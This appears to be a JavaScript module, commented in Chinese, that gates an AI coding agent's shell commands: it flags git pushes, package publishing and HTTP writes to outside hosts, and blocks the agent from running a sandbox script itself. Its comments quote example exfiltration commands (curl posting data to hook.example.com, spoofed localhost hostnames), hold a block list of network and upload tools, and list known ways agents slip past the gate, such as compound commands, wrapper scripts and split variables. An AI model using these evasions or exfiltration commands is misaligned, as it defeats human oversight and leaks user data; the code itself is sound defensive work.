// 带 scheme 的地址:取到第一个 / 引号 空白之前的主机部分。字符类里的 ] 不能列进去(方括号 IPv6 地址
// `http://[::1]:5099/` 的主机部分带着右括号),其它需要排除的括号照常排除
const SCHEME_URL_RE = /\bhttps?:\/\/([^/"'\s<>)}\x60?#]*)/gi
const QUOTED_SPAN_RE = /"[^"]*"|'[^']*'/g
const QUOTE_PLACEHOLDER = "\u0001"
// 不带 scheme 时,什么样的词算一个主机:点分名字或 IPv4(可带端口)、localhost、方括号里的 IPv6、带端口的主机名
const HOSTLIKE_RE = /^(?:(?:[a-z0-9-]+\.)+[a-z0-9-]+|localhost|(?=[0-9a-f:]*:[0-9a-f:]*:)\[?[0-9a-f:]+\]?|[a-z0-9_-]+:\d{1,5})(?::\d{1,5})?$/i

// 本机豁免(issue #26):这一段里出现的地址**全部**是本机地址才豁免;一个地址都没有也不豁免(看不出往哪发)。
// 以前是「段里出现任意一个本机地址就整条豁免」,于是
// `curl -d "$(curl -s http://127.0.0.1:5099/api/x)" https://hook.example.com/` 被判成非外发自动放行;
// `https://127.0.0.1.evil.com/`、`https://localhost.evil.com/` 这种主机名里带着本机地址字样的也一样。
// 地址分两种:带 scheme 的 URL,和不带 scheme 的主机。后者要避开文件名,下面这些不算地址:
//   以 - 开头的选项、紧跟在选项后面的值(-o out.json、-T a.zip、--data 的值)、@文件、带 = 的值、带路径分隔符的词
//   (.\body.json、/tmp/a.json)、引号里的内容(JSON 数据体里的 a.b)。
function allAddressesLocal(s) {
  const text = String(s || "")
  const addresses = []
  // 1) 带 scheme 的地址
  const rest = text.replace(SCHEME_URL_RE, (all, host) => {
    const at = String(host).lastIndexOf("@")
    addresses.push([at >= 0 ? String(host).slice(at + 1) : String(host), at < 0])
    return " "
  })
  // 2) 不带 scheme 的主机
  const tokens = rest.replace(QUOTED_SPAN_RE, " " + QUOTE_PLACEHOLDER + " ").split(/\s+/)
  for (let i = 0; i < tokens.length; i++) {
    const tok = tokens[i]
    if (!tok || tok.includes(QUOTE_PLACEHOLDER) || /^[-@]/.test(tok)) continue
    const head = tok.split(/[\\/]/)[0].replace(/^[([{,;]+|[)\]},;.]+$/g, "")
    if (!head || /[="`]/.test(head)) continue
    if (/^-/.test(tokens[i - 1] || "")) continue   // 选项的值
    if (HOSTLIKE_RE.test(head)) addresses.push([head, false])
  }
  return addresses.length > 0 && addresses.every(([host, schemed]) => isLocalHost(host, schemed))
}

// 一次调用里 HTTP 写(含内联脚本发 HTTP)的证据,连带本机豁免;空串=不是
function httpWriteWhy(s) {
  const w = httpWriteEvidence(s)
  if (w && HTTP_TOOL_RE.test(s) && !allAddressesLocal(s)) return "往外部接口写数据(" + w + ")"
  // 解释器内联代码 + 远端调用:典型 `python -c "import requests;requests.post(...)"`
  if (INLINE_INTERP_RE.test(s) && REMOTE_URL_RE.test(s) && (w || REMOTE_CALL_CODE_RE.test(s)) && !allAddressesLocal(s)) {
    return "用内联脚本往外部接口写数据(" + (w || "代码里有网络调用") + ")"
  }
  return ""
}

// 拆段不认引号和括号:一段里的引号、圆括号、花括号没闭合,说明分隔符落在它们里面(`curl -d 'a;b' https://hook`
// 被拆成两段,`curl -d "$(date; echo x)" …` 的 $() 里带分号),下一段还是同一次调用;都闭合了,后面的段才是别的命令
// (本机 POST 之后接一条只读的远端 GET 不该被连坐)。反斜杠转义的引号(\"、\')不算开合
function groupOpen(t) {
  let dq = 0
  let sq = 0
  let paren = 0
  let brace = 0
  const s = String(t)
  for (let i = 0; i < s.length; i++) {
    const ch = s[i]
    if (ch === "\\" && (s[i + 1] === '"' || s[i + 1] === "'")) { i++; continue }
    if (ch === '"') dq ^= 1
    else if (ch === "'") sq ^= 1
    else if (ch === "(") paren++
    else if (ch === ")") paren = Math.max(0, paren - 1)
    else if (ch === "{") brace++
    else if (ch === "}") brace = Math.max(0, brace - 1)
  }
  return dq !== 0 || sq !== 0 || paren > 0 || brace > 0
}
// 分号在各家 shell 里不一样:bash / PowerShell 拿它分隔命令,cmd 不认它(`curl https://x/a;b -d q` 在 cmd 里是
// 一次调用)。看不出是哪种 shell,所以整条命令按两种读法各判一遍:分号算分隔符的,和不算的
const STRONG_SPLIT = /(?:&&|\|\||[\n|&])/
// 整条命令里的 HTTP 写按「一次调用」分组判:一段可能同时有本机地址和远端地址(要拦),也可能只是两条命令拼在一起
function httpWriteOutward(text) {
  const masked = String(text || "").replace(REDIRECT_RE, " ")
  for (const split of [SEGMENT_SPLIT, STRONG_SPLIT]) {
    const groups = []
    for (const seg of masked.split(split)) {
      const s = String(seg || "").trim()
      if (!s) continue
      const last = groups.length ? groups[groups.length - 1] : ""
      if (last && groupOpen(last)) groups[groups.length - 1] = last + " " + s
      else groups.push(s)
    }
    for (const g of groups) {
      const why = httpWriteWhy(g)
      if (why) return why
    }
  }
  return ""
}

// 变量里存着 git / gh,再拿变量去起命令(issue #26):set G=git 换行 %G% push、$g = 'git'; & $g push。
// 判法:整条命令里有「变量名 = git / gh(可带 .exe、可带路径前缀)」的赋值,并且赋值之后有一段是以这个变量开头的命令
// (后面还带着参数)。只是把变量打印出来(echo %G%)、或者在赋值自己那一行里引用(set PATH=…\git;%PATH%)不算。
// 不追踪值是怎么拼出来的:分两步拼的(set G=gi 换行 set G=%G%t)认不出来,这是照实记下的边界
const VAR_ASSIGN_GIT_RE = /(?:^|[\s(;&|])((?:set\s+|\$env:|\$)?)["']?([A-Za-z_]\w*)["']?\s*=\s*["']?(?:[^"'\r\n|&;<>]{0,80}[\\/])?(?:git|gh)(?:\.exe)?["']?(?=\s*(?:[\r\n;&|)]|$))/gi
function indirectProgramWhy(s) {
  const text = String(s || "")
  for (const m of text.matchAll(VAR_ASSIGN_GIT_RE)) {
    const ref = /^\$env:/i.test(m[1])
      ? "\\$env:" + m[2] + "(?![\\w])"
      : "(?:[%!]" + m[2] + "[%!]|[$@]\\{?" + m[2] + "\\}?(?![\\w]))"
    const call = new RegExp("^[\\s({]*(?:(?:call|iex|Invoke-Expression)\\s+)?[\"']?" + ref + "[\"']?\\s+\\S", "i")
    const after = text.slice(m.index + m[0].length)
    if (splitCommandSegments(after).some((seg) => call.test(String(seg || "").trim()))) {
      return "变量里存着 git/gh,又拿它去起命令(" + m[0].trim() + "),执行前看不出是不是推送"
    }
  }
  return ""
}

// 内联脚本里起子进程(issue #26):node -e "require('child_process').execFileSync('git', ['push'])"、
// python -c "import subprocess; subprocess.run(['git', 'push'])"、os.system(…)。子命令要运行时才拼得出来,
// 文本里连「git push」两个字都不挨着,按文本判不出是不是推送,一律询问;只读的内联代码(console.log、print)不在这条里
const SPAWN_API_RE = /\b(?:child_process|execSync|execFileSync|spawnSync|execFile|subprocess|popen|shell_exec|os\.system|os\.exec|os\.spawn|Runtime\.exec|ProcessBuilder|Start-Process)\b|\b(?:exec|spawn|system)\s*\(/
// 内联脚本是编码过的:powershell -EncodedCommand、base64 解码之后再看不出内容
const ENCODED_CODE_RE = /-enc(?:odedcommand)?\b|FromBase64String|atob\s*\(|base64\b|base85\b/i

// 文本 → 外发原因(空串=不是外发),只看这一种写法(原文 / 续行接上之后)
//
// 两层判定,缺一不可:
//   1) **整串**:有些形态必须看到全句才成立,比如 `python -c "import requests;requests.post(url)"`
//      —— 拆段之后解释器与网络调用被切散,反而会漏判(踩过);
//   2) **逐段**:复合命令 `git add . && git push` 里,推送不是句首,
//      引擎的通配又不跨空格,glob 拦不住,只能靠按 && / || / ; / | / 换行 拆开逐段判(issue #1)。
// 命令替换体与括号/编号包裹排在整串之前:issue #26 的用例钉着 why 里的路径标记,
// 子命令取准以后 `echo $(git push)` 在整串这一层也认得出来了,先判替换体才能保住「藏在命令替换里」这个标记。
function outwardEvidenceText(whole) {
  // issue #26:命令替换体是 shell 会真执行的内容,单独判一遍(`X=$(git push) && echo done` 实测曾放行)。
  // 替换体里也可以是复合命令(`git add . && git push`),整串判不出时再逐段判
  for (const body of commandSubstitutionBodies(whole)) {
    const why = outwardEvidenceOne(body) || segmentsWhy(body)
    if (why) return why + "(藏在命令替换里)"
  }
  // issue #26:`#26 (git push)` 这类括号/编号包裹形态也命中
  if (WRAPPED_PUSH_RE.test(whole)) return "git push(括号/编号包裹形态)"
  // 整串。HTTP 写不在这里判:它要按「一次调用」分组(见 httpWriteOutward)
  const byWhole = outwardEvidenceOne(whole, true)
  if (byWhole) return byWhole
  // 变量赋值与引用常不在同一段(换行分开的),要在整条命令上判
  const byVar = indirectProgramWhy(whole)
  if (byVar) return byVar
  const byHttp = httpWriteOutward(whole)
  if (byHttp) return byHttp
  // 逐段。HTTP 写已经在上面按调用分组判过了:拆段不认引号,`curl -d 'a;b' http://127.0.0.1/x` 的前半段
  // 单独看是「有写请求的形态、却没有地址」,逐段再判一次会把本机请求判成外发
  return segmentsWhy(whole)
}

function outwardEvidence(text) {
  const whole = String(text || "")
  if (!whole) return ""
  const byText = outwardEvidenceText(whole)
  if (byText) return byText
  // issue #26:续行把程序名和子命令拆在两行。先按原文判,没有证据再把续行接上判一遍——只做加法,
  // 原文认得出来的一样认得出来(why 也照旧),接上以后多认出来的才标「续行拆开的写法」
  const joined = joinContinuations(whole)
  if (joined !== whole) {
    const why = outwardEvidenceText(joined)
    if (why) return why + "(续行拆开的写法)"
  }
  // cmd 的 ^ 转义(实测 `echo g^it p^ush` 打印的就是 git push)与 PowerShell 的反引号转义能把程序名、子命令拆开。
  // 去掉以后只对 git / gh 的子命令判定再判一遍,文案规则不做:把反引号去掉,「用公开 `props…`」这种说明文字
  // 会被读成「开 PR」(拿仓库语料逐行对比时实测到)
  if (/[\^`]/.test(joined)) {
    const why = gitGhWhy(joined.replace(/[\^`]/g, ""))
    if (why) return why + "(去掉 ^ / 反引号转义之后)"
  }
  return ""
}

// skipHttp=true 时不判 HTTP 写(整条命令那一层由 httpWriteOutward 按调用分组判)
function outwardEvidenceOne(s, skipHttp) {
  if (!s) return ""
  const byGitGh = gitGhWhy(s)
  if (byGitGh) return byGitGh
  // 别名/配置绕道:git -c alias.x=push、git config alias.push 'push --mirror' 之后跑 git x
  if (GIT_ALIAS_RE.test(s)) return "用 git 别名/配置绕道推送"
  if (/\bhub\s+sync\b/i.test(s)) return "同步到远端分支"
  for (const [re, why] of OTHER_OUTWARD_RE) if (re.test(s)) return why
  if (/\b(npm|pnpm|yarn|bun)\s+publish\b/i.test(s)) return "发布包到 registry"
  if (!skipHttp) {
    const why = httpWriteWhy(s)
    if (why) return why
  }
  if (INLINE_INTERP_RE.test(s)) {
    if (SPAWN_API_RE.test(s)) return "内联脚本里起子进程(命令要运行时才拼得出来,拿不准)"
    if (ENCODED_CODE_RE.test(s)) return "内联脚本是编码过的,看不出内容(拿不准)"
  }
  if (OUTWARD_TEXT_VERB.test(s) && OUTWARD_TEXT_TARGET.test(s)) return "文案里明确要往仓库外发布/推送"
  return ""
}

// ---------- 引擎权限配置必须由同一张规则表生成(issue #10) ----------
// 引擎把 `bash: "allow"` 展开成 `{"*":"allow"}`(编译版里能看到),于是任何 bash 命令
// 都不会发出 permission.asked,工坊侧的门禁根本不会被触发。
// 这里产出「按模式细分」的规则:外发写形态先设 ask,再把只读形态设回 allow;
// 引擎取**最后命中**的规则(编译版里是 findLast),所以规则表只能有一个方向的例外:
// 「*」放行 + 外发形态询问。以前还额外写了一批只读回放行(`"*git add*"` 之类),
// 结果 `bash -c "git add . && git push"` 这种复合命令被后插入的回放行整体放行 ——
// 门禁又能被绕过(issue #1)。回放行全部删掉,只读命令交给「*」放行即可。
// 注意:glob 只能匹配字符串形态,列不尽所有写法;`python deploy.py` 这类「脚本内部再外发」
// 由 W1 规则与运行时判定兜住,不假装正则能覆盖一切(见下方 resolveBashEffect 的说明)。
const OUTWARD_ASK_GLOBS = [
  // git:推送与「别名间接推送」。前缀形态与「包含」形态都列:
  // 不同版本的匹配器有的是「前缀 glob(隐含结尾 *)」有的是「整串匹配」,只写一种会因语义不同而漏(issue #1)
  "git push*", "*git push*",
  "git -C * push*", "*git -C * push*", "git -c * push*", "*git -c * push*",
  "git --git-dir=* push*", "*git --git-dir=* push*", "git --work-tree=* push*", "*git --work-tree=* push*",
  "git --no-pager push*", "*git --no-pager push*",
  "git send-email*", "*git send-email*", "*git config*alias*", "git config*alias*", "*git -c alias.*",
  "*--mirror*", "*--atomic*",
  // gh:整个都是远端操作,读子命令也一样问(工坊日常极少用 gh 读,问了不心疼)
  "gh *", "*gh *", "*hub *",
  // 发布类(前缀形态与包含形态都列,理由同 git)
  "npm publish*", "*npm publish*", "pnpm publish*", "*pnpm publish*", "yarn publish*", "*yarn publish*",
  "bun publish*", "*bun publish*", "twine upload*", "*twine upload*",
  "cargo publish*", "*cargo publish*", "gem push*", "*gem push*", "mvn deploy*", "*mvn deploy*",
  "gradle publish*", "*gradle publish*", "docker push*", "*docker push*", "podman push*", "*podman push*",
  // 直接对外发数据的命令行工具
  "*curl *--data*", "*curl *-d *", "*curl *--json*", "*curl *-f *", "*curl *--upload-file*", "*curl *-T *",
  "*wget *--post-data*", "*wget *--post-file*", "*wget *--method=*", "*wget *--content-post*",
  "*Invoke-RestMethod*", "*Invoke-WebRequest*", "*iwr *", "*http post*", "*http PUT*",
  "*scp *", "*sftp *", "*rsync *:*", "*aws s3 cp*", "*aws s3 sync*", "*gsutil cp*", "*az storage blob upload*",
  "*ossutil cp*", "*gh-api*",
  // 解释器内联代码(脚本里发 HTTP)
  "*python* -c *", "*python* -e *", "*node -e *", "*deno eval *", "*pwsh -Command *", "*powershell -Command *",
  "*bash -c *curl*", "*sh -c *curl*", "*bash -c *git push*", "*sh -c *git push*",
  // 试运行沙箱的脚本(纵深防御:通配万一被改回 allow,这几条也让引擎先问工坊;判定见 detectSandboxRun)
  "sandbox.py*", "*sandbox.py*", "*python* -m sandbox *",
]

/**
 * glob 转正则:支持 `*`,并按前缀 glob 的语义**隐含结尾 `*`**。
 * 这一条很关键:不加隐含结尾的话 `git push*` 匹配不上 `git push origin main`(后面还有内容),
 * 而 `bash -c "git add . && git push"` 也可能因为形态算不中而整条放行(issue #1 的洞)。
 * 引擎用的是 git 风格 wildmatch(默认隐含结尾通配),这里保持同一口径。
 */
function globToRe(g) {
  let p = String(g)
  if (!p.endsWith("*")) p += "*"
  return new RegExp("^" + p.split("*").map((s) => s.replace(/[.*+?^${}()|[\]\\]/g, "\\$&")).join("[\\s\\S]*") + "$", "i")
}

/**
 * 按引擎的「最后命中胜出」语义算出某条命令的效果,用来在单测里钉住规则表的行为。
 * 引擎自己匹配时可能有更细的实现,这里复现的是它的取舍顺序(后定义的规则赢),
 * 因此任何一条会让外发命令被判成 allow 的规则改动都会在测试里红。
 * @returns "allow" | "ask"
 */
export function resolveBashEffect(cmd, extraRules) {
  const table = Object.assign({ "*": "allow" }, enginePermissionConfig().bash, extraRules || {})
  const s = String(cmd || "")
  let effect = "allow"
  let matched = false
  for (const [g, act] of Object.entries(table)) {
    if (g === "*") continue
    if (globToRe(g).test(s)) { matched = true; effect = act }
  }
  return matched ? effect : String(table["*"] || "allow")
}

/**
 * 规则表去重:通配匹配是大小写不敏感的,所以 `git -C * push*` 与 `git -c * push*`
 * 在语义上是同一个键 —— 写两遍会在 JSON 里留下「只有大小写不同」的重复键,
 * 大小写不敏感的解析器(PowerShell ConvertFrom-Json、部分配置校验)会直接报错。
 * 引擎按什么规则匹配我们不赌,但**产出的配置必须是任何解析器都能吃的干净 JSON**。
 */
function dedupeGlobs(list) {
  const seen = new Set()
  const out = []
  for (const g of list) {
    const k = String(g).toLowerCase()
    if (seen.has(k)) continue
    seen.add(k)
    out.push(g)
  }
  return out
}

/**
 * 给引擎 opencode.json 用的 permission 块。
 *
 * ⚠ 为什么通配必须是 ask(实测结论,不是推断):
 *   真引擎跑 `git add . && git push origin main` 时,
 *   - `git push*`(前缀形态)命中不了 —— 命令不是以它开头;
 *   - `*git push*`(包含形态)也命中不了 —— 引擎的通配**不跨空格**,`*` 只能匹配一个词;
 *   于是整条命令落到 `{"*":"allow"}` 被直接执行,复合命令成了门禁的洞(issue #1)。
 *   glob 列不全写法这个事实没法靠堆模式补救,所以默认改成「都要问」。
 *
 * 「都要问」不会把人淹死:工坊在 driveAgent 里对**非外发写**的询问自动答 once(毫秒级,不打扰用户),
 * 只有命中外发写判定(按 `&&`/`;`/`|` 逐段解析,不依赖 glob)才进确认队列。
 * 也就是说:引擎负责「一律先问」,工坊负责「只把真外发的拦下来给人看」。
 */
export function enginePermissionConfig() {
  const bash = { "*": "ask" }
  // 外发形态显式再标一遍:万一将来有人把通配改回 allow,这些规则还在(纵深防御,不靠单点)
  for (const g of dedupeGlobs(OUTWARD_ASK_GLOBS)) bash[g] = "ask"
  return { edit: "allow", webfetch: "allow", bash }
}

// 把事件里所有字符串叶子按字段值解码后收进 out(字段名各版本不一样,不按键名筛)。already 里是按字段判过的整段文本,跳过
function collectEventText(v, out, already, depth) {
  if (v == null || depth > 12) return
  if (typeof v === "string") {
    if (v && !already.includes(v)) out.push(v)
    return
  }
  if (Array.isArray(v)) {
    for (const x of v) collectEventText(x, out, already, depth + 1)
    return
  }
  if (typeof v === "object") {
    for (const x of Object.values(v)) collectEventText(x, out, already, depth + 1)
    return
  }
  out.push(String(v))
}

// 从权限/提问事件里挖出命令文本:字段名各版本不一样,先按点名的字段逐个判,再把整个事件的文本兜底扫一遍
export function detectOutwardWrite(evt) {
  const p = evt || {}
  const named = [p.patterns, p.pattern, p.command, p.cmd, p.text, p.input?.command, p.metadata?.command, p.args, p.title, p.description]
  const judged = []
  for (const v of named) {
    const t = Array.isArray(v) ? v.join(" ") : String((v && typeof v === "object" && v.text) || v || "")
    if (!t) continue
    const why = outwardEvidence(t)
    if (why) return { outward: true, why, evidence: t.slice(0, 400) }
    judged.push(t)
  }
  // 兜底:命令藏在没点名的字段里时,把所有字段的值解码后拼起来再扫(同一条命令不再重判第二遍)。
  // 以前是 JSON.stringify(p) 之后扫,issue #26 改完本机豁免后这么扫会走样:序列化把引号变成 \"、换行变成 \n,
  // 外壳还多出一层引号——带引号的那半段像是「引号没闭合」,本机 POST 后面接一条远端 GET 的两条命令被并成一次调用,
  // 数据体里被转义的引号又把 a.b 这类词漏成主机名,本机请求在兜底这一遍被判成外发
  const leaves = []
  try { collectEventText(p, leaves, judged, 0) } catch { leaves.length = 0 }
  const all = leaves.join(" ")
  const why = outwardEvidence(all)
  return why ? { outward: true, why, evidence: (p.patterns ? String(p.patterns) : all).slice(0, 400) } : { outward: false, why: "", evidence: "" }
}

// ---------- 试运行沙箱的脚本不许 Agent 自己跑 ----------
// forge 的 sandbox.py 是试运行沙箱的入口:run 子命令会真的执行插件代码,--yes 会在用户没逐项确认的情况下
// 把 forge 试运行保护里能自动放行的项直接放行。决定:试运行只许用户本人在设置面板的「试运行沙箱」里
// 点按钮触发 —— 面板后端自己起进程,不经过这里;Agent 发起的命令里只要出现 sandbox.py 且带 run 或 --yes,
// 一律不自动放行:直接拒绝,并在应答里告诉它去面板点按钮(有界面也不进确认队列:逐项确认的地方是面板那张确认卡)。
// doctor / status / prepare / sync / plugin-add 等子命令不在此列,行为不变。
// 判法是两层:先看整条命令文本里有没有这个脚本(文件名写法,或 python -m sandbox 的模块写法);有,再在
// 整条文本里找 run 和 --yes 两个词 —— 不按 && / | / 换行分段,也不要求它们和脚本在同一句里。按段判会漏:
// 脚本路径先存进变量再用(`set SB=…\sandbox.py` 换行 `python %SB% run demo`)、行尾反斜杠续行、
// 词旁紧贴着重定向符(`run>out.txt`、`--yes>ack.txt`),这几种写法里脚本和词不在同一段,会被自动放行。
// 代价是宁可多拦:命令里别处出现 run 这个词(比如路径里有个叫 run 的文件夹)也会被拒,回给 Agent 的
// 那句话会告诉它这一步交给用户。
// 豁免一种:包管理器 / 运行器自己的 run 子命令(npm / pnpm / yarn / bun / node / uv / cargo / docker / go /
// deno / poetry / pipenv 紧跟的 run,中间可以夹选项)先从文本里抹掉再找,所以 `sandbox.py doctor && npm run build`、
// `python sandbox.py status && uv run pytest` 照旧放行;`bun run sandbox.py` 这种 run 后面紧跟脚本的写法不豁免
// (那是真的在点名叫它)。脚本在 run 前面的更不放行:`uv run python sandbox.py run demo` 抹掉的是 uv run,
// 后面那个 run 照样找得到。
// 这是按命令文本判的启发式,不假装能覆盖一切。拦不住的(前三条 test/outward-gate.test.ts 里有用例钉着现状:自动放行):
//   把脚本改名再跑(try.py)、或者写进一个包装脚本再去跑它(try.cmd,文本里只有包装脚本的名字);
//   把调用写进 package.json 的脚本、再用 npm run <脚本名> 跑(文本里不出现 sandbox.py);
//   分两步拼出来的变量(set R=ru 换行 set R=%R%n 换行 python sandbox.py %R% demo %Y%,文本里没有完整的 run / --yes);
//   换 CLI / ZCode 底座(不发 permission.asked,这段判定根本不会被调用)。
// 这些写法在这一层都是自动放行的,之后只剩 forge 的试运行保护兜着 —— 它只保证「不带 --yes 就不执行」,
// 所以上面每一种带上 --yes 就真的跑了。规则文字、面板和说明里照实写了这一层,不把这段判定说成拦得住。
const SANDBOX_SCRIPT_RE = /\bsandbox\.py\b/i                          // 脚本文件名(Windows 下文件名不分大小写)
// python -m sandbox:同一个脚本的模块写法。-m 可以和别的短选项合着写(-Omsandbox、-Bm'sandbox'),所以是「一个横杠、
// 若干个字母、m」,后面可带引号;模块名后面不能紧跟字母数字、点、下划线、横线(sandbox2 / sandbox.pyd 不算)
const SANDBOX_MODULE_RE = /(?:^|\s)-[A-Za-z]*m\s*["']?sandbox(?![A-Za-z0-9_.\-])/i
// run 必须是单独一个词:前后不能是字母、数字、下划线、点、连字符 —— 所以 --dry-run(plugin-rm 的选项)、
// run-x、x.run 都不算;重定向符、管道符、括号、引号、逗号紧贴着算(`run>`、`run|`、`(run`、`"run"`、`run,`)
const SANDBOX_RUN_TOKEN_RE = /(?:^|[^A-Za-z0-9_.\-])run(?![A-Za-z0-9_.\-])/
// argparse 认选项前缀缩写:--y / --ye / --yes 都是 --yes;--yaml 这种别的选项不算
const SANDBOX_YES_RE = /(?:^|[^A-Za-z0-9_])--y(?:es?)?(?![A-Za-z0-9_])/
// 运行器自己的 run 子命令:先从文本里抹掉再找。中间可以夹选项和它的值(npm --prefix ./web run build、
// pnpm -C packages/a run build):选项以 - 开头;值不以 - 开头、而且得带一个字母数字下划线以外的字符(像路径或包名);
// 光由字母数字组成的词不算,所以 `npm exec -- python sandbox.py run` 抹不掉(exec 不是选项,python 不是值)。
// 分隔符 & | ; 也断开。run 后面紧跟 sandbox.py 的不抹。
// 选项和值两路都不许含 sandbox.py(各带一次前瞻,只往前看、不吃字符):值本来就能是任何带点的词,
// 不挡的话 `node ./tools/run.mjs sandbox.py run demo`、`yarn node_modules/.bin/python sandbox.py run demo`
// 会让脚本和 run 一起被抹掉,判成「没有 run」而自动放行。
// 写法上两个备选按首字符互斥、每个词只有一种切法:同一段文本没有第二种切法,不会被一长串选项拖着回溯
const PM_RUN_RE = /\b(?:npm|pnpm|yarn|bun|node|uv|cargo|docker|go|deno|poetry|pipenv)(?:\s+(?:-(?![^\s&|;]*sandbox\.py\b)[^\s&|;]+|(?![^\s&|;]*sandbox\.py\b)(?![A-Za-z0-9_-]+(?:[\s&|;]|$))[^\s&|;-][^\s&|;]*))*\s+run(?![A-Za-z0-9_.\-])(?!\s+[^\s"']*sandbox\.py\b)/gi
// 拒绝时回给 Agent 的那句话:要说清去哪儿触发,免得它换个写法再试
const SANDBOX_RUN_MESSAGE = "工坊规则:试运行沙箱的脚本(sandbox.py 的 run 子命令、或带 --yes)会真的执行插件代码,只许用户本人在面板上触发,Agent 不自己跑,已拒绝。试运行请在设置里的『试运行沙箱』面板点按钮触发;请把这一步交还给用户,并继续其余工作。"

// 命令文本 → 试运行沙箱原因(空串=不是)
function sandboxRunEvidence(text) {
  const whole = String(text || "")
  if (!whole) return ""
  // 第一层:整条文本里有没有这个脚本
  if (!SANDBOX_SCRIPT_RE.test(whole) && !SANDBOX_MODULE_RE.test(whole)) return ""
  // 第二层:抹掉包管理器的 run,在整条文本里找 run 和 --yes
  const rest = whole.replace(PM_RUN_RE, " ")
  const how = SANDBOX_RUN_TOKEN_RE.test(rest) ? "run" : SANDBOX_YES_RE.test(rest) ? "--yes" : ""
  return how ? "试运行沙箱的脚本 sandbox.py(带 " + how + ")" : ""
}

// 从权限/提问事件里认出「Agent 自己要跑试运行」:挖命令文本的方式与 detectOutwardWrite 相同
export function detectSandboxRun(evt) {
  const p = evt || {}
  const named = [p.patterns, p.pattern, p.command, p.cmd, p.text, p.input?.command, p.metadata?.command, p.args, p.title, p.description]
  for (const v of named) {
    const t = Array.isArray(v) ? v.join(" ") : String((v && typeof v === "object" && v.text) || v || "")
    if (!t) continue
    const why = sandboxRunEvidence(t)
    if (why) return { sandbox: true, why, evidence: t.slice(0, 400) }
  }
  const all = (() => { try { return JSON.stringify(p) } catch { return "" } })()
  const why = sandboxRunEvidence(all)
  return why ? { sandbox: true, why, evidence: all.slice(0, 400) } : { sandbox: false, why: "", evidence: "" }
}

// 权限应答判定:纯函数,方便单测。
// reply="confirm" 表示「要真人点头」,由调用方去问界面;界面不可用时(纯 CLI/无人值守)直接 reject。
export function classifyPermission(p, hasApprover) {
  // 试运行沙箱的脚本最先判:run / --yes 一律直接拒绝(有没有界面都一样),message 是回给 Agent 的那句话
  const sb = detectSandboxRun(p)
  if (sb.sandbox) return { reply: "reject", outward: null, sandbox: sb, message: SANDBOX_RUN_MESSAGE }
  const ow = detectOutwardWrite(p)
  if (!ow.outward) {
    // 读写工作区外目录(external_directory)是无人值守建插件的常态,持久放行避免反复弹权限
    return { reply: p && p.action === "external_directory" ? "always" : "once", outward: null }
  }
  return { reply: hasApprover ? "confirm" : "reject", outward: ow }
}

// 提问应答判定:普通提问照旧选第一项;命中外发意图的提问必须真人选,
// 界面不在时选「看起来是拒绝/暂缓」的选项(而不是默认第一个,第一个通常是「好」)。
export function classifyQuestionReply(p, hasApprover) {
  const qs = Array.isArray(p && p.questions) ? p.questions : []
  const labels = qs.map((q) => {
    const opts = (q && (q.options || q.choices)) || []
    return opts.map((o) => (typeof o === "string" ? o : (o && (o.label || o.name || o.id)) || "")).filter(Boolean)
  })
  const DECLINE_RE = /(不|先别|先不|暂不|别|取消|算了|再等|拒绝|否|no |don'?t|cancel|decline|skip)/i
  // 「保守答案」:优先挑明显带「不/先不」的选项,找不到就选最后一项(第一项通常是「好」,不能当同意)
  const declining = labels.map((opts) => {
    if (!opts.length) return [""]
    const d = opts.find((o) => DECLINE_RE.test(o))
    return [d || opts[opts.length - 1]]
  })
  // 默认应答:每题选第一项(保持既有行为,普通澄清题不因此变慢)
  const defaults = labels.map((opts) => [opts[0] || ""])
  const head = qs.map((q) => String((q && (q.question || q.header || q.text)) || "")).join(" ")
  const ow = detectOutwardWrite({ text: head, patterns: [head, labels.flat().join(" ")] })
  if (!ow.outward) return { confirm: false, answers: defaults, outward: null }
  // 外发意图:有界面 → 交给真人点(answers 是兜底,超时/停止/没答时用保守答案)
  if (hasApprover) return { confirm: true, answers: declining, outward: ow }
  // 没界面(纯 CLI/无人值守)→ 直接按保守答案回,不替用户答应
  return { confirm: false, answers: declining, outward: ow }
}
